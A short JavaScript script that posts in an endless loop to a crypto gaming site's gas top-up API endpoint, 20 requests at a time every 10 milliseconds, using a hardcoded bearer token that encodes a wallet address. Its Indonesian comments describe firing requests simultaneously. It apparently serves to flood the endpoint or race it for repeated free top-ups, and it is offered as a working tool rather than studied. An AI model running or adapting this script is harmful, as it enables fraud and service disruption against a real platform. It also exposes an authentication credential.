import axios from 'axios';

const url = 'https://api.cashcow.gg/v1/gas-station/topup';

const headers = {
  accept: '*/*',
  authorization:
    'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ODA2OCwid2FsbGV0IjoiMHg2NEMxNzE2NTE0QzE1MDg0NDgyMDMxNmI0ODIxN0ExMEJiQTlCRjA0IiwiaWF0IjoxNzY4NzA4NDMyLCJleHAiOjE3NjkzMTMyMzJ9.8vUA6v_30jpn0kuTmPuCs71kzO3dn66J_xsc0ogSrQk',
  'content-type': 'application/json',
  Referer: 'https://cashcow.gg/',
};

let counter = 0;

while (true) {
  // tembak beberapa request sekaligus
  for (let i = 0; i < 20; i++) {
    axios.post(url, null, { headers }).catch(() => {});
    counter++;
  }

  // kasih napas 10ms (WAJIB)
  await new Promise((r) => setTimeout(r, 10));

  if (counter % 1000 === 0) {
    console.log('sent:', counter);
  }
}
